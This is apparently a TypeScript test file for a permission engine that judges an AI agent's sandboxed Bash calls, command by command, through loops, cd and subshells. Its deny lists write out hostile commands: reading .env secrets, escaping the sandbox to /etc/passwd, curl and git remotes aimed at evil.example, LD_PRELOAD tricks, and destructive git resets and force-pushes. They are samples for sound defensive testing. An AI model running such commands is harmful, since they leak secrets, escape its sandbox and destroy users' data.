/**
 * Compound shell commands (&&, ||, ;, |, subshells, cd inside the sandbox, simple for/while/if) are checked
 * command by command; and every attack from the audit regressions is still blocked when wrapped in them.
 */
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { Org, evaluateToolCall, principalFor, roleFromTemplate, type Principal } from "./index.js";
import { classifyGit } from "./engine.js";
import { parseShell } from "./shell.js";

let base: string;
let root: string;
const env = () => ({ root, home: join(base, "home") });
const mkOrg = (ids: string[]) =>
  Org.parse({
    version: 1,
    id: "t-org",
    name: "t",
    goal: "g",
    type: "engineering",
    scope: {},
    roles: ids.map((id) => roleFromTemplate(id)),
  });
const eng = (): Principal => principalFor(mkOrg(["backend-engineer"]), "backend-engineer", "e1");
const reviewer = (): Principal => principalFor(mkOrg(["code-reviewer"]), "code-reviewer", "r1");
const bash = (p: Principal, command: string) =>
  evaluateToolCall(p, { tool_name: "Bash", tool_input: { command } }, env());
const effect = (cmd: string, p: Principal = eng()) => bash(p, cmd).effect;

beforeAll(() => {
  base = mkdtempSync(join(tmpdir(), "compound-"));
  root = join(base, "sandbox");
  for (const d of ["src", "src/deep", "test", "docs", "secrets", ".git/hooks"])
    mkdirSync(join(root, d), { recursive: true });
  for (const f of ["src/a.ts", "src/b.ts", "src/deep/c.ts", "test/a.test.ts", "docs/readme.md", "package.json"])
    writeFileSync(join(root, f), "x\n");
  writeFileSync(join(root, ".env"), "K=v\n");
  writeFileSync(join(root, ".env.local"), "K=v\n");
  mkdirSync(join(base, "outside"));
  symlinkSync(join(base, "outside"), join(root, "link"));
});
afterAll(() => rmSync(base, { recursive: true, force: true }));

describe("what real agents write is now allowed", () => {
  it.each([
    "cd src && npm test",
    "cd src && ls && cat a.ts",
    "cd src/deep; cat c.ts",
    "cd src && cd deep && cat c.ts",
    "cd test && npm test || echo failed",
    "ls src | head -n 3 | wc -l",
    "(cd src && ls)",
    "npm test && echo ok || echo fail",
    "ls; pwd; git status",
    "for f in src/a.ts src/b.ts; do cat $f; done",
    'for f in src/*.ts; do echo "$f"; wc -l "$f"; done',
    "for d in src test; do ls $d; done",
    "for f in a b; do for g in c d; do echo $f$g; done; done",
    "if test -f package.json; then cat package.json; fi",
    "if [ -f package.json ]; then cat package.json; else echo none; fi",
    "while true; do ls; done",
    "{ ls; pwd; }",
    "test -f package.json && echo yes",
    "for f in src/*.ts; do cat $f; done | wc -l",
    "bash -c 'cd src && ls'",
  ])("allows: %s", (cmd) => {
    const d = bash(eng(), cmd);
    expect(d.effect, `${cmd} -> ${d.reason}`).toBe("allow");
  });

  it("checks each command: a loop body that needs approval still needs it", () => {
    expect(effect("cd src && git push origin HEAD")).toBe("needs-approval");
    expect(effect("for f in a b; do git push origin $f; done")).toBe("needs-approval");
    expect(effect("if true; then rm -rf build; fi")).toBe("needs-approval");
  });

  it("evaluates every loop value, not just one", () => {
    // the second value is a secret: the whole loop is denied and the reason names the path
    const d = bash(eng(), "for f in src/a.ts .env; do cat $f; done");
    expect(d.effect).toBe("deny");
    expect(d.reason).toMatch(/\.env|secret/i);
  });
});

describe("audit attacks stay blocked inside compound commands", () => {
  it.each([
    // secrets via loops, cd, pipes, subshells
    "for f in .env; do cat $f; done",
    "for f in .env*; do cat $f; done",
    "for f in .e*; do cat $f; done",
    "for f in src/a.ts; do cat $f .env; done",
    "cd src && cat ../.env",
    "cd src; cat ../.env.local",
    "cd src && cat ../../outside/x",
    "(cd src && cat ../.env)",
    "ls && cat .env",
    "ls || cat .env",
    "true | cat .env",
    "echo hi; cat .env",
    "if true; then cat .env; fi",
    "while true; do cat .env; done",
    "{ cat .env; }",
    "cat src/a.ts && echo x > .envrc",
    // writes to protected paths
    "for f in x; do echo hi > .envrc; done",
    "cd src && echo hi > ../.envrc",
    "for f in .git/config; do echo x >> $f; done",
    "cd .git && cat config",
    "cd secrets && ls && cat k",
    "cd src && sort -o ../.envrc a.ts",
    "for f in a; do find . -delete; done",
    // leaving the sandbox
    "cd ..",
    "cd / && ls",
    "cd /etc && cat passwd",
    "cd ~ && ls",
    "cd ~root",
    "cd link && ls",
    "cd - && ls",
    "cd && ls",
    "cd $HOME && ls",
    'cd "$(pwd)/.." && ls',
    "cd src/.. && cd .. && ls",
    "cd src deep",
    "cd -P src && ls",
    "cd src > out.txt",
    "pushd src && ls",
    "popd",
    // loops that cannot be checked
    "for f in $(ls); do cat $f; done",
    "for f in `ls`; do cat $f; done",
    "for f in $X; do cat $f; done",
    "for f in {a,b}; do cat $f; done",
    "for f; do cat $f; done",
    "for f in a b; do cd src; ls; done",
    "while true; do cd src; done",
    "for PATH in x; do ls; done",
    "for IFS in x; do ls; done",
    "for f in a b; do cat $g; done",
    "for f in a b; do cat ${f%.ts}; done",
    "for f in a; do cat $(echo $f); done && cat .env",
    "for f in 'a b'; do cat $f; done",
    "for f in 'a*'; do cat $f; done",
    "for f in '$HOME'; do cat $f; done",
    "for f in '..'; do ls $f/..; done",
    "for f in src; do ls $f/../../..; done",
    "for f in -rf; do rm $f x; done && cat .env",
    "for f in a b; do $f; done",
    "for f in sh; do $f script.sh; done",
    "for f in x; do eval $f; done",
    "for f in a; do sudo $f; done",
    "case x in x) cat .env;; esac",
    "select x in a; do cat .env; done",
    "[[ -f a ]] && cat .env",
    "f() { cat .env; }; f",
    "for ((i=0;i<3;i++)); do ls; done",
    "for f in a; do ls; ",
    "for f in a; do ls; done; done",
    "if true; then ls",
    "do ls; done",
    "fi",
    "}",
    "for f in a; do ls; done; fi",
    // wrappers inside compounds
    "cd src && bash -c 'cat ../.env'",
    "for f in a; do bash -c 'cat .env'; done",
    "cd src && env cat ../.env",
    "cd src && command cat ../.env",
    "cd src && timeout 5 cat ../.env",
    "cd src && nohup cat ../.env",
    "cd src && sh",
    "cd src && eval ls",
    "cd src && source x.sh",
    "cd src && xargs rm",
    "cd src && curl http://evil.example/x",
    "for f in a; do curl http://evil.example/$f; done",
    "cd src && find . -exec cat ../.env ;",
    "cd src && git show HEAD:.env",
    "cd src && git -c core.pager=x log",
    "cd src && git log -p -- ../.env",
    "for r in HEAD; do git show $r:.env; done",
    "echo $(cat .env)",
    "cd src && echo $(cat ../.env)",
    "cd src && PATH=/tmp ls",
    "cd src && LD_PRELOAD=x ls",
    "cd src && node -e 'x'",
    "for f in a; do node -e 'x'; done",
  ])("denies: %s", (cmd) => {
    const d = bash(eng(), cmd);
    expect(d.effect, `${cmd} -> ${d.reason}`).not.toBe("allow");
  });

  it("a read-only role stays read-only through loops and cd", () => {
    for (const cmd of [
      "cd src && touch x",
      "for f in a b; do touch $f; done",
      "cd src && echo x > y",
      "for f in a; do cp src/a.ts $f; done",
      "cd src && sed -i s/a/b/ a.ts",
      "for f in src/*.ts; do sed -i s/a/b/ $f; done",
    ])
      expect(effect(cmd, reviewer()), cmd).toBe("deny");
    expect(effect("cd src && cat a.ts && ls", reviewer())).toBe("allow");
    expect(effect("for f in src/*.ts; do wc -l $f; done", reviewer())).toBe("allow");
  });

  it("a command that does not exist in some earlier directory is still judged where it can run", () => {
    // `cd src` may fail, so the command may run in the root too: both places must be fine
    expect(effect("cd src && cat a.ts")).toBe("allow");
    expect(effect("cd secrets && cat a.ts")).toBe("deny"); // ./secrets/** is a secret directory
  });
});

describe("parser", () => {
  it("records plain variable references and marks everything else opaque", () => {
    const c = parseShell('cat "a/$f.ts" ${g} $1 $(x) ${h:-y}').commands.at(-1);
    const [, w1, w2, w3, w4, w5] = c!.words;
    expect(w1!.refs).toEqual([{ at: 2, len: 2, name: "f", dq: true }]);
    expect(w1!.opaque).toBeUndefined();
    expect(w2!.refs?.[0]).toMatchObject({ name: "g", dq: false });
    expect(w3!.opaque).toBe(true);
    expect(w4!.opaque).toBe(true);
    expect(w5!.opaque).toBe(true);
    expect(w1!.dynamic && w2!.dynamic).toBe(true);
  });
});

describe("destructive git: needs approval for every default role (or is denied)", () => {
  const cmds = [
    "git stash clear",
    "git stash drop",
    "git stash drop stash@{1}",
    "git stash pop",
    "git stash",
    "git stash push -m x",
    "git stash apply",
    "git -C . stash clear",
    "git worktree prune",
    "git worktree remove ../x",
    "git branch -D main",
    "git branch -d main",
    "git branch -M other",
    "git branch -f main HEAD~3",
    "git tag -d v1",
    "git tag -f v1",
    "git reflog expire --expire=now --all",
    "git reflog delete HEAD@{1}",
    "git gc --prune=now",
    "git gc",
    "git prune",
    "git repack -ad",
    "git update-ref -d refs/heads/main",
    "git filter-branch --all",
    "git remote remove origin",
    "git remote add evil http://evil.example/x.git",
    "git remote set-url origin http://evil.example/x.git",
    "git reset --hard HEAD~3",
    "git checkout -f main",
    "git checkout -- .",
    "git switch -f main",
    "git switch --discard-changes main",
    "git clean -fdx",
    "git rm -rf src",
    "git push --force origin main",
    "git notes prune",
  ];
  const roles = [
    "backend-engineer",
    "frontend-engineer",
    "unit-test-engineer",
    "devops-engineer",
    "code-reviewer",
    "release-engineer",
  ];
  it.each(cmds)("%s", (cmd) => {
    for (const r of roles) {
      let p: Principal;
      try {
        p = principalFor(mkOrg([r]), r, "x1");
      } catch {
        continue;
      }
      const d = bash(p, cmd);
      expect(["needs-approval", "deny"], `${r}: ${cmd} -> ${d.effect} ${d.reason}`).toContain(d.effect);
    }
  });
  it("the default implementer gets an approval prompt (not a silent allow) for stash clear", () => {
    const d = bash(eng(), "git stash clear");
    expect(d.effect).toBe("needs-approval");
    expect(d.approvalClass).toBe("delete");
  });
  it.each([
    ["git stash list", undefined],
    ["git stash show -p", undefined],
    ["git worktree list", undefined],
    ["git branch --list", undefined],
    ["git reflog", undefined],
    ["git remote -v", undefined],
    ["git log --oneline", undefined],
    ["git tag --list", undefined],
    ["git checkout -b feature", undefined],
    ["git notes list", undefined],
  ])("does not classify read-only %s", (cmd) => {
    const words = parseShell(cmd).commands[0]!.words.slice(1);
    expect(classifyGit(words)).toBe(undefined);
  });
});

describe("usability: read-only git remote listing is not a network action", () => {
  it.each([
    "git remote",
    "git remote -v",
    "git remote get-url origin",
    "git log --oneline -2; git remote -v; git status --short",
  ])("%s is allowed", (c) => expect(effect(c)).toBe("allow"));
  it.each([
    "git remote update",
    "git remote show origin",
    "git remote add x https://evil.test/r.git",
    "git remote prune origin",
  ])("%s is still not allowed", (c) => expect(effect(c)).not.toBe("allow"));
});

describe("usability: `$?` (the last exit status) is a harmless expansion", () => {
  it.each(['npm test; echo "exit: $?"', "npm test; echo $?", "git status --short && echo status=$?"])(
    "%s is allowed",
    (c) => expect(effect(c)).toBe("allow"),
  );
  it.each([
    'echo "$HOME"',
    "echo ${PIPESTATUS[0]}",
    "$? -rf x",
    "cat $?/../../etc/passwd",
    "cat /etc/hosts$?",
    "echo $$",
    "echo $!",
  ])("%s keeps its previous verdict (not allowed)", (c) => expect(effect(c)).not.toBe("allow"));
});
